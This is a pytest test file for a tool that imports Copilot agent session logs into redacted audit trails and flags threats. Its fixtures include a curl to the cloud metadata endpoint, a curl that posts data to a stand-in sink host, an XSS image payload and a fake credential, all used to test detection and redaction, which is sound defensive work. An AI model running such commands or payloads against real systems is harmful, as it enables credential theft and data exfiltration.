from __future__ import annotations

import json
import os
import sqlite3
from dataclasses import replace
from importlib.resources import files
from uuid import UUID, uuid4

import httpx
import pytest

from sitrails.agent_glass import AgentGlass
from sitrails.app import create_app
from sitrails.cli import doctor
from sitrails.collector import CopilotCollector, discover_directories
from sitrails.copilot import CopilotAdapter, SessionFormatError, reconstruct
from sitrails.models import AlertQuery, Event
from sitrails.storage import SCHEMA_VERSION, Store

CREATED = 1791130000000
CANARY = "sk-copilotSyntheticCredential123456"


def native_request(state=1):
    return {
        "requestId": "request-1",
        "timestamp": CREATED + 1000,
        "modelId": "copilot-fixture-model",
        "agent": {"id": "github.copilot.editsAgent"},
        "message": {"text": f"Inspect auth.py; fake key {CANARY}", "parts": []},
        "modelState": {"value": state, "completedAt": CREATED + 3000},
        "responseTimestamp": CREATED + 2000,
        "promptTokens": 8,
        "completionTokens": 4,
        "response": [
            {"value": "<img src=x onerror=alert(1)>Done.", "supportHtml": True},
            {"kind": "thinking", "value": "synthetic-hidden-reasoning"},
            {
                "kind": "toolInvocationSerialized",
                "toolId": "read_file",
                "toolCallId": "call-1",
                "isComplete": True,
                "toolSpecificData": {
                    "kind": "input",
                    "rawInput": '{"password":"synthetic-tool-secret"}',
                },
                "resultDetails": {"output": "synthetic tool output"},
            },
            {"kind": "newUnknownPart", "value": "unsupported content must not persist"},
        ],
    }


def native_document(requests=None):
    return {
        "version": 3,
        "sessionId": "native-session-1",
        "creationDate": CREATED,
        "requests": [native_request()] if requests is None else requests,
        "inputState": {"inputText": "Unsent draft must not persist"},
        "pendingRequests": [{"message": "Queued request must not persist"}],
    }


def record(kind, data, index, parent=None):
    return {
        "type": kind,
        "id": f"event-{index}",
        "parentId": parent,
        "timestamp": f"2026-10-04T17:00:{index:02d}Z",
        "data": data,
    }


def sdk_records():
    return [
        record(
            "session.start",
            {"sessionId": "sdk-session-1", "version": 1, "selectedModel": "copilot-sdk-fixture"},
            0,
        ),
        record(
            "user.message",
            {"content": f"Hello {CANARY}", "transformedContent": "must not persist transformed"},
            1,
            "event-0",
        ),
        record("assistant.turn_start", {"turnId": "turn-1"}, 2, "event-1"),
        record(
            "assistant.message",
            {
                "content": "I will call a tool",
                "reasoningText": "synthetic-hidden-reasoning",
                "toolRequests": [
                    {
                        "toolCallId": "call-1",
                        "name": "read_file",
                        "arguments": {"password": "synthetic-tool-secret"},
                    }
                ],
            },
            3,
            "event-2",
        ),
        record(
            "tool.execution_start",
            {"toolCallId": "call-1", "toolName": "read_file", "arguments": {"path": "auth.py"}},
            4,
            "event-3",
        ),
        record(
            "tool.execution_complete",
            {
                "toolCallId": "call-1",
                "success": True,
                "result": {"content": "reported tool output"},
            },
            5,
            "event-4",
        ),
        record("assistant.turn_end", {"turnId": "turn-1"}, 6, "event-5"),
        record("hook.start", {"input": {"content": "hook content must not persist"}}, 7, "event-6"),
        record("system.message", {"content": "system content must not persist"}, 8, "event-7"),
    ]


def write_log(path, records):
    path.write_text("".join(json.dumps(record) + "\n" for record in records))


@pytest.fixture
def native_source(tmp_path):
    path = tmp_path / "workspace/chatSessions"
    path.mkdir(parents=True)
    return path


@pytest.fixture
def sdk_source(tmp_path):
    path = tmp_path / "sdk-session"
    path.mkdir()
    write_log(path / "events.jsonl", sdk_records())
    return path


def test_native_readonly_redacted_relationships_and_restarts(settings, native_source):
    path = native_source / f"{uuid4()}.jsonl"
    write_log(path, [{"kind": 0, "v": native_document()}])
    original = path.read_bytes()
    stamp = path.stat().st_mtime_ns
    store = Store(settings.home)
    collector = CopilotCollector(native_source, store, True, settings.max_body_bytes)
    collector.scan()
    assert collector.state.status == "watching"
    assert collector.state.imported_events == 4
    assert path.read_bytes() == original and path.stat().st_mtime_ns == stamp
    trail = store.trails()["items"][0]
    assert trail["capture_mode"] == "session" and trail["status"] == "ok"
    assert trail["model"] == "copilot-fixture-model"
    assert trail["request_count"] == 1 and trail["tokens"] == 12
    assert trail["tool_count"] == 1 and trail["source_types"] == "copilot_session"
    exported = store.export(collector.adapter.native(native_document()).trail_id)
    encoded = json.dumps(exported)
    for secret in (
        CANARY,
        "synthetic-hidden-reasoning",
        "synthetic-tool-secret",
        "Unsent draft",
        "Queued request",
        "unsupported content must not persist",
    ):
        assert secret not in encoded
        assert all(
            secret.encode() not in file.read_bytes()
            for file in settings.home.rglob("*")
            if file.is_file()
        )
    assistant = next(event for event in exported["events"] if event["kind"] == "assistant.message")
    assert assistant["attributes"]["reasoning_parts_omitted"] == 1
    assert all(e["evidence"]["type"] == "reported" for e in exported["events"])
    assert len(exported["relationships"]) == 2
    assert exported["events"][2]["redactions"]["sensitive_field"] == 1
    collector.scan()
    assert collector.state.imported_events == 4
    reopened = CopilotCollector(native_source, Store(settings.home), True, settings.max_body_bytes)
    reopened.scan()
    assert reopened.state.imported_events == 0
    assert store.trails()["total"] == 1


@pytest.mark.parametrize("source_kind", ["native", "sdk"])
@pytest.mark.parametrize("capture_payloads", [True, False])
@pytest.mark.parametrize("retain", [True, False])
@pytest.mark.parametrize("behavior", ["metadata", "outbound", "mapped"])
def test_metadata_collector_capture_to_alert(
    settings, native_source, sdk_source, source_kind, capture_payloads, retain, behavior,
):
    command = "curl http://169.254.169.254/latest/meta-data/" if behavior == "metadata" else (
        "curl --data synthetic-probe https://sink.invalid/receipt"
    )
    arguments = {"url": "https://sink.invalid", "method": "POST", "body": "synthetic-probe"} \
        if behavior == "mapped" else {"command": command}
    tool = "http_request" if behavior == "mapped" else "run_in_terminal"
    if source_kind == "native":
        request = native_request()
        request["message"] = {"text": "Review instance configuration"}
        request["response"] = [{
            "kind": "toolInvocationSerialized", "toolId": tool,
            "toolCallId": "metadata-fixture", "isComplete": True,
            "toolSpecificData": {"kind": "input", "rawInput": json.dumps(arguments)}
            if behavior == "mapped" else {
                "kind": "terminal", "commandLine": {"original": command},
            },
        }]
        directory = native_source
        path = directory / f"{uuid4()}.jsonl"
        write_log(path, [{"kind": 0, "v": native_document([request])}])
    else:
        directory = sdk_source
        path = directory / "events.jsonl"
        write_log(path, [
            record("session.start", {"sessionId": "metadata-fixture", "version": 1}, 0),
            record("tool.execution_start", {
                "toolCallId": "metadata-fixture", "toolName": tool,
                "arguments": arguments,
            }, 1, "event-0"),
        ])
    before = path.read_bytes()
    store = Store(settings.home)
    store.save_preferences({
        "audit_trails_enabled": retain, "outbound_policy_enabled": behavior != "metadata",
        "approved_request_origins": ["https://approved.invalid"],
        "http_tool_mappings": [{"source_type": "copilot_session", "tool": "http_request"}]
        if behavior == "mapped" else [],
    })
    collector = CopilotCollector(directory, store, capture_payloads, settings.max_body_bytes)
    collector.scan()
    store.scan_threats()
    collector.scan()
    store.scan_threats()
    assert collector.state.status == "watching"
    assert path.read_bytes() == before
    report = store.threat_alerts(AlertQuery())
    expected_rules = (
        {"cloud-metadata-access"} if behavior == "metadata"
        else {"outbound-destination-mismatch", "new-destination-egress"}
    ) if capture_payloads else set()
    assert {item["rule_id"] for item in report["items"]} == expected_rules
    assert report["total"] == len(expected_rules)
    if capture_payloads:
        alert = next(item for item in report["items"]
                     if item["rule_id"] != "new-destination-egress")
        assert alert["rule_id"] == (
            "cloud-metadata-access" if behavior == "metadata" else "outbound-destination-mismatch"
        )
        assert alert["source"] == "copilot_session"
        event = store.event(UUID(alert["event_id"]))
        assert event["kind"] == ("tool.reported" if source_kind == "native" else "tool.started")
        assert event["source"]["instance"] == str(directory)
    else:
        assert report["coverage"]["unavailable"] > 0


def test_mutation_operations_and_partial_write(settings, native_source):
    path = native_source / f"{uuid4()}.jsonl"
    pending_request = native_request(0)
    pending_request["response"] = []
    operations = [
        {"kind": 0, "v": native_document([])},
        {"kind": 1, "k": ["customTitle"], "v": "Initial title"},
        {"kind": 3, "k": ["customTitle"]},
        {"kind": 2, "k": ["requests"], "v": [pending_request]},
    ]
    write_log(path, operations)
    collector = CopilotCollector(native_source, Store(settings.home), True, settings.max_body_bytes)
    collector.scan()
    batch, _ = collector.adapter.load(path)
    assert collector.store.trail(batch.trail_id)["status"] == "active"
    assert len(collector.store.events(batch.trail_id)["items"]) == 2
    patch = {
        "kind": 1,
        "k": ["requests", 0, "modelState"],
        "v": {"value": 1, "completedAt": CREATED + 3000},
    }
    fragment = json.dumps(patch)
    with path.open("a") as handle:
        handle.write(fragment[:20])
    collector.scan()
    assert collector.state.status == "waiting_for_write"
    with path.open("a") as handle:
        handle.write(fragment[20:] + "\n")
    collector.scan()
    assert collector.state.status == "watching"
    assert collector.store.trail(batch.trail_id)["status"] == "ok"
    assert collector.store.events(batch.trail_id)["total"] == 3
    completed_request = pending_request.copy()
    completed_request["modelState"] = {"value": 1, "completedAt": CREATED + 3000}
    write_log(path, [{"kind": 0, "v": native_document([completed_request])}])
    collector.scan()
    assert collector.store.events(batch.trail_id)["total"] == 3


def test_in_progress_native_updates_reach_trails_and_agent_glass(settings, native_source):
    request = native_request(0)
    request["response"] = []
    path = native_source / f"{uuid4()}.jsonl"
    write_log(path, [{"kind": 0, "v": native_document([request])}])
    store = Store(settings.home)
    glass = AgentGlass(True, settings.max_body_bytes)
    collector = CopilotCollector(
        native_source,
        store,
        True,
        settings.max_body_bytes,
        on_session_update=glass.sync_copilot,
    )

    collector.scan()
    batch, _ = collector.adapter.load(path)
    events = store.events(batch.trail_id)["items"]
    assert [event["status"] for event in events] == ["ok", "active"]
    first = glass.snapshot()
    assert first["sessions"][0]["title"] == "Inspect auth.py; fake key [REDACTED]"
    assert first["sessions"][0]["status"] == "active"
    assert first["sessions"][0]["items"][0]["kind"] == "copilot_snapshot"
    first_input = first["sessions"][0]["items"][0]["payload"]["input"]
    assert first_input.startswith("Inspect auth.py")
    assert CANARY not in first_input

    request["response"] = [
        {"kind": "markdownContent", "content": {"value": "Partial response"}},
        {
            "kind": "toolInvocationSerialized",
            "toolId": "read_file",
            "toolCallId": "call-1",
            "isComplete": False,
            "invocationMessage": "Reading auth.py",
            "toolSpecificData": {"filePath": "auth.py", "startLine": 1, "endLine": 80},
        },
    ]
    write_log(path, [{"kind": 0, "v": native_document([request])}])
    collector.scan()
    update = glass.snapshot(first["cursor"])
    payload = update["sessions"][0]["items"][0]["payload"]
    assert payload["response"] == "Partial response"
    updated_batch, _ = collector.adapter.load(path)
    reported = next(event for event, _ in updated_batch.events if event.kind == "tool.reported")
    assert payload["tools"] == [
        {
            "name": "read_file", "status": "active", "message": "Reading auth.py",
            "timestamp": reported.timestamp.isoformat(),
            "timestamp_precision": "session_snapshot", "call_id": "call-1",
            "details": {
                "invocationMessage": "Reading auth.py",
                "toolSpecificData": {"filePath": "auth.py", "startLine": 1, "endLine": 80},
            },
        }
    ]

    request["response"][1]["isComplete"] = True
    request["response"][1]["pastTenseMessage"] = "Read auth.py"
    request["modelState"] = {"value": 1, "completedAt": CREATED + 3000}
    write_log(path, [{"kind": 0, "v": native_document([request])}])
    collector.scan()
    final = glass.snapshot(update["cursor"])
    assert final["sessions"][0]["status"] == "ok"
    assert final["sessions"][0]["items"][0]["payload"]["status"] == "ok"
    assert final["sessions"][0]["items"][0]["payload"]["tools"][0]["message"] == "Read auth.py"
    assert store.trail(batch.trail_id)["status"] == "ok"


def test_agent_glass_groups_native_sessions_by_vscode_install(settings, tmp_path):
    glass = AgentGlass(True, settings.max_body_bytes)
    installs = [
        ("Code", "workspace-a", "stable-a"),
        ("Code", "workspace-a", "stable-b"),
        ("Code - Insiders", "workspace-c", "insiders-c"),
    ]
    for product, workspace, session_id in installs:
        directory = tmp_path / product / "User/workspaceStorage" / workspace / "chatSessions"
        request = native_request(0)
        request["response"] = []
        document = native_document([request])
        document["sessionId"] = session_id
        adapter = CopilotAdapter(directory, True, settings.max_body_bytes)
        glass.sync_copilot(adapter.native(document))

    sessions = list(glass.sessions.values())
    assert len(sessions) == 2
    stable = next(session for session in sessions if session.agent.startswith("VS Code / Copilot"))
    assert any(session.agent.startswith("VS Code Insiders / Copilot") for session in sessions)
    assert stable.active_requests == 2


def test_visible_copilot_reasoning_is_opt_in_redacted_and_live(settings, native_source):
    request = native_request(0)
    request["response"][1]["value"] = ["Visible Copilot reasoning ", CANARY]
    path = native_source / f"{uuid4()}.jsonl"
    write_log(path, [{"kind": 0, "v": native_document([request])}])
    store = Store(settings.home)
    glass = AgentGlass(True, settings.max_body_bytes, capture_copilot_reasoning=True)
    collector = CopilotCollector(
        native_source,
        store,
        True,
        settings.max_body_bytes,
        on_session_update=glass.sync_copilot,
        capture_reasoning=True,
    )

    collector.scan()
    batch, _ = collector.adapter.load(path)
    exported = store.export(batch.trail_id)
    encoded = json.dumps(exported)
    assert "Visible Copilot reasoning" in encoded
    assert CANARY not in encoded
    response = next(event for event in exported["events"] if event["kind"] == "assistant.message")
    assert response["attributes"]["reasoning_visibility"] == "provider_reported_user_visible"
    glass_payload = glass.snapshot()["sessions"][0]["items"][0]["payload"]
    assert "Visible Copilot reasoning" in glass_payload["reasoning"]
    assert CANARY not in glass_payload["reasoning"]


def test_mutation_array_truncation_and_invalid_paths():
    assert reconstruct(
        [
            {"kind": 0, "v": {"items": [1, 2, 3]}},
            {"kind": 2, "k": ["items"], "i": 1, "v": [4]},
            {"kind": 1, "k": ["items", 0], "v": 5},
        ]
    ) == {"items": [5, 4]}
    for operation in [
        {"kind": 99},
        {"kind": 1, "k": [], "v": 1},
        {"kind": 2, "k": ["items"], "i": 100, "v": []},
        {"kind": 1, "k": ["missing", "child"], "v": 2},
        {"kind": 1, "k": ["items", -1], "v": 2},
    ]:
        with pytest.raises(SessionFormatError):
            reconstruct([{"kind": 0, "v": {"items": [1]}}, operation])
    with pytest.raises(SessionFormatError):
        reconstruct([{"kind": 1, "k": ["value"], "v": 2}])


def test_sdk_incremental_capture_and_metadata_only(settings, sdk_source):
    store = Store(settings.home)
    collector = CopilotCollector(sdk_source, store, False, settings.max_body_bytes)
    collector.scan()
    batch, _ = collector.adapter.load(sdk_source / "events.jsonl")
    exported = store.export(batch.trail_id)
    assert exported["trail"]["status"] == "ok"
    assert exported["trail"]["tokens"] is None
    assert exported["trail"]["request_count"] == 1
    assert not exported["payloads"]
    assert "reported tool output" not in json.dumps(exported)
    assert all(e["attributes"]["capture"] == "metadata_only" for e in exported["events"])
    completed = next(e for e in exported["events"] if e["kind"] == "tool.completed")
    assert completed["actor"]["name"] == "read_file"
    assert completed["attributes"]["execution_evidence"] == "session_report"
    assert exported["trail"]["tool_count"] == 1
    original_count = exported["trail"]["event_count"]
    appended = [
        record("user.message", {"content": "Second turn"}, 9, "event-8"),
        record("assistant.turn_start", {"turnId": "turn-2"}, 10, "event-9"),
    ]
    with (sdk_source / "events.jsonl").open("a") as handle:
        handle.write("".join(json.dumps(r) + "\n" for r in appended))
    collector.scan()
    summary = store.trail(batch.trail_id)
    assert summary["status"] == "active" and summary["request_count"] == 2
    assert summary["event_count"] > original_count
    collector.scan()
    assert store.trail(batch.trail_id) == summary


def test_sdk_visible_reasoning_reaches_trails_and_agent_glass(settings, sdk_source):
    records = [record for record in sdk_records() if record["type"] != "assistant.turn_end"]
    records[3]["data"]["reasoningText"] = f"Visible SDK reasoning {CANARY}"
    records.append(
        record(
            "tool.execution_start",
            {
                "toolCallId": "think-call",
                "toolName": "think",
                "arguments": {"thought": "Visible Copilot think segment"},
            },
            9,
            "event-3",
        )
    )
    write_log(sdk_source / "events.jsonl", records)
    store = Store(settings.home)
    glass = AgentGlass(True, settings.max_body_bytes, capture_copilot_reasoning=True)
    collector = CopilotCollector(
        sdk_source,
        store,
        True,
        settings.max_body_bytes,
        on_session_update=glass.sync_copilot,
        capture_reasoning=True,
    )

    collector.scan()
    batch, _ = collector.adapter.load(sdk_source / "events.jsonl")
    exported = store.export(batch.trail_id)
    encoded = json.dumps(exported)
    assert "Visible SDK reasoning" in encoded
    assert "Visible Copilot think segment" in encoded
    assert CANARY not in encoded
    assert CANARY not in encoded
    assert any(event["kind"] == "assistant.reasoning" for event in exported["events"])
    snapshot = glass.snapshot()["sessions"][0]
    assert snapshot["agent"] == "Copilot SDK"
    assert snapshot["title"] == "Hello [REDACTED]"
    assert snapshot["status"] == "active"
    assert "Visible SDK reasoning" in snapshot["items"][-1]["payload"]["reasoning"]
    assert "Visible Copilot think segment" in snapshot["items"][-1]["payload"]["reasoning"]

    records.append(record("assistant.turn_end", {"turnId": "turn-1"}, 10, "event-5"))
    write_log(sdk_source / "events.jsonl", records)
    collector.scan()
    final = glass.snapshot()
    assert final["sessions"][0]["status"] == "ok"


def test_sdk_content_allowlist_redaction_and_tool_failure(settings, sdk_source):
    records = sdk_records()
    records[5]["data"]["success"] = False
    write_log(sdk_source / "events.jsonl", records)
    collector = CopilotCollector(sdk_source, Store(settings.home), True, settings.max_body_bytes)
    collector.scan()
    batch, _ = collector.adapter.load(sdk_source / "events.jsonl")
    exported = collector.store.export(batch.trail_id)
    text = json.dumps(exported)
    for value in (
        CANARY,
        "synthetic-tool-secret",
        "synthetic-hidden-reasoning",
        "hook content must not persist",
        "system content must not persist",
        "must not persist transformed",
    ):
        assert value not in text
    assert "reported tool output" in text
    assert exported["trail"]["status"] == "error"
    result = next(e for e in exported["events"] if e["kind"] == "tool.completed")
    start = next(e for e in exported["events"] if e["kind"] == "tool.started")
    assert any(
        edge["source_event_id"] == result["event_id"]
        and edge["target_event_id"] == start["event_id"]
        for edge in exported["relationships"]
    )


def test_invalid_files_are_visible_and_recoverable(settings, native_source):
    path = native_source / f"{uuid4()}.jsonl"
    write_log(path, [{"kind": 0, "v": native_document()}])
    with path.open("a") as handle:
        handle.write("invalid complete record with synthetic-secret\n")
    collector = CopilotCollector(native_source, Store(settings.home), True, settings.max_body_bytes)
    collector.scan()
    assert collector.state.status == "degraded"
    assert collector.store.trails()["total"] == 1
    assert "synthetic-secret" not in json.dumps(collector.disclosure())
    write_log(path, [{"kind": 0, "v": native_document()}])
    collector.scan()
    assert collector.state.status == "watching" and not collector.state.errors
    assert collector.store.trails()["total"] == 1
    path.write_text("invalid again\n")
    collector.scan()
    path.unlink()
    collector.scan()
    assert collector.state.status == "watching"
    assert collector.store.trails()["total"] == 1


def test_limits_unsupported_versions_and_symlinks(settings, native_source, tmp_path, monkeypatch):
    path = native_source / f"{uuid4()}.jsonl"
    write_log(path, [{"kind": 0, "v": {**native_document(), "version": 99}}])
    collector = CopilotCollector(native_source, Store(settings.home), True, 1024)
    collector.scan()
    assert collector.state.status == "degraded"
    assert "versions" in collector.state.errors[0]
    monkeypatch.setattr("sitrails.copilot.MAX_SESSION_BYTES", 10)
    collector.scan()
    assert "versions" in collector.state.errors[0]
    with pytest.raises(SessionFormatError, match="10 bytes"):
        collector.adapter.load(path)
    if os.name != "nt":
        path.unlink()
        elsewhere = tmp_path / "elsewhere"
        elsewhere.write_text("not a session")
        path.symlink_to(elsewhere)
        collector.scan()
        assert "Symlinked" in collector.state.errors[0]


def test_oversized_source_is_rejected_before_body_read(tmp_path, monkeypatch):
    import os

    from sitrails.copilot import read_session

    path = tmp_path / "events.jsonl"
    path.write_bytes(b"x" * 2048)
    monkeypatch.setattr("sitrails.copilot.MAX_SESSION_BYTES", 1024)
    real_fdopen = os.fdopen

    class Guard:
        def __init__(self, handle):
            self.handle = handle

        def __enter__(self):
            return self

        def __exit__(self, *args):
            self.handle.close()

        def fileno(self):
            return self.handle.fileno()

        def read(self, *args):
            raise AssertionError("Oversized source must not be loaded into memory")

    monkeypatch.setattr("sitrails.copilot.os.fdopen", lambda *args: Guard(real_fdopen(*args)))
    with pytest.raises(SessionFormatError, match="1024 bytes"):
        read_session(path)


def test_oversized_event_content_is_omitted(settings, native_source):
    request = native_request()
    request["message"]["text"] = "large synthetic content" * 200
    path = native_source / f"{uuid4()}.json"
    path.write_text(json.dumps(native_document([request])))
    adapter = CopilotAdapter(native_source, True, 1024)
    batch, _ = adapter.load(path)
    event, payload = batch.events[0]
    assert payload is None and event.attributes["capture"] == "oversized"


def test_secret_changes_do_not_create_raw_fingerprints(settings, native_source):
    adapter = CopilotAdapter(native_source, True, settings.max_body_bytes)
    first = native_document()
    second = native_document()
    second["requests"][0]["message"]["text"] = first["requests"][0]["message"]["text"].replace(
        CANARY,
        "sk-otherSyntheticCredential987654",
    )
    assert (
        adapter.native(first).events[0][0].event_id == adapter.native(second).events[0][0].event_id
    )


def test_migration_from_schema_one_preserves_evidence(settings):
    settings.home.mkdir()
    event = Event(
        trail_id=uuid4(),
        source={"type": "fixture", "name": "Fixture", "instance": "local"},
        actor={"type": "system", "name": "Fixture"},
        kind="fixture.event",
        subject="Existing evidence",
    )
    with sqlite3.connect(settings.home / "sitrails.db") as db:
        db.executescript(files("sitrails").joinpath("migrations/001.sql").read_text())
        db.execute("PRAGMA user_version=1")
        stamp = event.timestamp.isoformat()
        db.execute(
            "INSERT INTO trails(trail_id,started_at,last_activity,status,model,agent)"
            "VALUES (?,?,?,'ok','existing','fixture')",
            (str(event.trail_id), stamp, stamp),
        )
        db.execute(
            "INSERT INTO events(event_id,trail_id,timestamp,kind,status,envelope,search_text)"
            "VALUES (?,?,?,?,?,?,?)",
            (
                str(event.event_id),
                str(event.trail_id),
                stamp,
                event.kind,
                "ok",
                event.model_dump_json(),
                "evidence",
            ),
        )
    store = Store(settings.home)
    assert store.trail(event.trail_id)["capture_mode"] == "proxy"
    assert store.events(event.trail_id)["items"][0]["subject"] == "Existing evidence"
    with store.connection() as db:
        assert db.execute("PRAGMA user_version").fetchone()[0] == SCHEMA_VERSION


async def test_passive_api_initial_scan_without_upstream(settings, sdk_source):
    from network import wait_for_catch_up

    calls = []

    def upstream(request):
        calls.append(request)
        raise AssertionError("Passive mode must not contact upstream")

    app = create_app(
        replace(settings, copilot_sessions=sdk_source, proxy_enabled=False, capture_content=False),
        httpx.MockTransport(upstream),
    )
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000"
        ) as client:
            await wait_for_catch_up(client)
            status = (await client.get("/api/status")).json()
            assert status["recording"] and not status["proxy_enabled"]
            assert status["copilot"]["status"] == "watching"
            assert status["copilot"]["directory"] == str(sdk_source)
            assert (await client.get('/api/trails?q=agent:"VS Code / Copilot"')).json()[
                "total"
            ] == 1
            assert (
                await client.post("/v1/chat/completions", json={"model": "test"})
            ).status_code == 404
            assert (await client.get("/v1/models")).status_code == 404
            count = status["copilot"]["imported_events"]
            scan = await client.post("/api/collectors/copilot/scan")
            assert scan.json()["imported_events"] == count
            assert (
                await client.post(
                    "/api/collectors/copilot/scan", headers={"origin": "https://evil.example"}
                )
            ).status_code == 403
    assert not calls


def test_discovery_is_metadata_only(settings, monkeypatch, tmp_path):
    monkeypatch.setattr("sitrails.collector.sys.platform", "linux")
    monkeypatch.setattr("sitrails.collector.Path.home", lambda: tmp_path)
    monkeypatch.delenv("XDG_CONFIG_HOME", raising=False)
    native = tmp_path / ".config/Code - Insiders/User/workspaceStorage/workspace/chatSessions"
    native.mkdir(parents=True)
    sdk = tmp_path / ".copilot/session-state/session"
    sdk.mkdir(parents=True)
    (sdk / "events.jsonl").write_text("invalid but must not be read")
    assert discover_directories() == [native, sdk]


def test_passive_doctor_skips_upstream(settings, sdk_source, monkeypatch, capsys):
    def fail(**kwargs):
        raise AssertionError("Doctor must not call an upstream in passive mode")

    monkeypatch.setattr("sitrails.cli.httpx.Client", fail)
    assert doctor(replace(settings, copilot_sessions=sdk_source, proxy_enabled=False))
    assert "not required" in capsys.readouterr().out


def test_source_scope_validation(settings, native_source, tmp_path):
    with pytest.raises(ValueError, match="existing"):
        replace(settings, copilot_sessions=tmp_path / "missing")
    with pytest.raises(ValueError, match="Choose"):
        replace(settings, copilot_sessions=tmp_path)
    with pytest.raises(ValueError, match="outside"):
        replace(settings, home=native_source / "capture", copilot_sessions=native_source)
    with pytest.raises(ValueError, match="requires"):
        replace(settings, proxy_enabled=False)


def test_nonregular_files_do_not_block_collection(settings, native_source):
    if not hasattr(os, "mkfifo"):
        pytest.skip("Requires POSIX named pipes")
    source = native_source / f"{uuid4()}.jsonl"
    os.mkfifo(source)
    collector = CopilotCollector(
        native_source, Store(settings.home), False, settings.max_body_bytes
    )
    collector.scan()
    assert collector.state.status == "degraded"
    assert "regular file" in collector.state.errors[0]


def test_import_batch_rolls_back_events_and_relationships(settings, native_source):
    from sitrails.models import Relationship

    adapter = CopilotAdapter(native_source, False, settings.max_body_bytes)
    batch = adapter.native(native_document())
    batch.relationships.append(
        Relationship(
            source_event_id=batch.events[0][0].event_id,
            target_event_id=uuid4(),
            kind="references",
        )
    )
    store = Store(settings.home)
    with pytest.raises(ValueError, match="absent"):
        store.import_session(batch)
    assert store.trails()["total"] == 0


async def test_combined_proxy_and_passive_capture_remain_separate(settings, sdk_source):
    app = create_app(
        replace(settings, copilot_sessions=sdk_source),
        httpx.MockTransport(
            lambda request: httpx.Response(200, json={"model": "fixture", "choices": []}),
        ),
    )
    async with app.router.lifespan_context(app):
        async with httpx.AsyncClient(
            transport=httpx.ASGITransport(app=app), base_url="http://127.0.0.1:8000"
        ) as client:
            result = await client.post("/v1/chat/completions", json={"model": "fixture"})
            assert result.status_code == 200
            trails = (await client.get("/api/trails")).json()
            assert trails["total"] == 2
            assert {trail["capture_mode"] for trail in trails["items"]} == {"proxy", "session"}
